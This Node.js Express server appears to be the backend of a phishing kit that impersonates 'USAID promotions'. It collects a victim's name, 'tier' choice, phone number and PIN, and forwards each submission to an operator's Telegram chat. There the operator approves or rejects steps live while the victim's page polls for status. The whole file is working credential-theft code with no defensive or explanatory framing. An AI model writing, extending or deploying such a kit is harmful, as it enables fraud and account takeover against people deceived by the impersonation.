require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');
const { bot, esc, safeSend } = require('./telegram');
const db = require('./db');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const wrap = fn => (req, res) => fn(req, res).catch(err => {
  console.error("SERVER ERROR:", err);
  res.status(500).json({ error: 'Server error' });
});

// ---------- SESSION ----------
app.post('/api/session', wrap(async (req, res) => {
  const sessionId = crypto.randomBytes(16).toString('hex');
  await db.createSession(sessionId);
  res.json({ sessionId });
}));

// ---------- PAGE 2 (USAID TIER SELECTION) ----------
app.post('/api/submit-page4', wrap(async (req, res) => {
  const { sessionId, data } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page4: data, status: 'pending_4' });

  const msg =
    `🇺🇸 *USAID PROMOTIONS — STEP 1*\n\n` +
    `*Name:* ${esc(data.fullName)}\n` +
    `*Tier Chosen:* ${esc(data.employment)}\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve Step 1', callback_data: `approve_4:${sessionId}` },
        { text: '❌ Reject',  callback_data: `reject_4:${sessionId}` }
      ]]
    }
  });
  res.json({ success: true });
}));

// ---------- PAGE 3 (PHONE & PIN) ----------
app.post('/api/submit-page5-6', wrap(async (req, res) => {
  const { sessionId, page5, page6 } = req.body;
  
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page5, page6, status: 'pending_56' });

  let p4Name = "Unknown";
  let p4Tier = "Unknown";
  if (session.page4) {
    try { 
      const parsed = JSON.parse(session.page4);
      p4Name = parsed.fullName; 
      p4Tier = parsed.employment;
    } catch(e){}
  }
  
  const msg =
    `🔐 *USAID PHONE & PIN SUBMITTED — STEP 2*\n\n` +
    `*Name:* ${esc(p4Name)}\n` +
    `*Tier:* ${esc(p4Tier)}\n\n` +
    `*— LOGIN DETAILS —*\n` +
    `Phone Number: ${esc(page5.q1)}\n` +
    `PIN: \`${esc(page5.q2)}\`\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [{ text: '✅ Approve PIN (Complete)', callback_data: `correct_all:${sessionId}` }],
        [{ text: '❌ Reject PIN', callback_data: `wrong_4:${sessionId}` }]
      ]
    }
  });
  res.json({ success: true });
}));

// ---------- STATUS ----------
app.get('/api/status/:sessionId', wrap(async (req, res) => {
  const session = await db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Not found or expired' });
  res.json({ status: session.status });
}));

// ---------- TELEGRAM CALLBACKS ----------
bot.on('callback_query', async (query) => {
  try {
    const [command, sessionId] = query.data.split(':');
    const msgId = query.message.message_id;
    const chatId = query.message.chat.id;

    const session = await db.getSession(sessionId);
    if (!session) {
      return bot.answerCallbackQuery(query.id, { text: 'Session expired.' });
    }

    const actions = {
      approve_4:   { status: 'approved_4',   label: '✅ APPROVED (Step 1)' },
      reject_4:    { status: 'rejected_4',   label: '❌ REJECTED (Step 1)' },
      correct_all: { status: 'completed',    label: '✅ PIN APPROVED — COMPLETE' },
      wrong_4:     { status: 'rejected_pin', label: '❌ PIN REJECTED' }
    };
    
    const action = actions[command];
    if (!action) return bot.answerCallbackQuery(query.id, { text: 'Unknown action.' });

    await db.updateSession(sessionId, { status: action.status });

    const originalText = query.message.text;
    
    await bot.editMessageText(`${originalText}\n\n————————————\n*STATUS:* ${action.label}`, {
      chat_id: chatId, 
      message_id: msgId, 
      parse_mode: 'Markdown',
      reply_markup: { inline_keyboard: [] }
    });
    
    bot.answerCallbackQuery(query.id, { text: 'Status Updated!' });
  } catch (err) {
    console.error('callback error:', err.message);
    try { bot.answerCallbackQuery(query.id, { text: 'Error.' }); } catch {}
  }
});

// ---------- START ----------
const PORT = process.env.PORT || 3000;

db.init()
  .then(() => app.listen(PORT, () => console.log(`✅ Server on port ${PORT}`)))
  .catch(err => {
    console.error('❌ DB init failed:', err);
    process.exit(1);
  });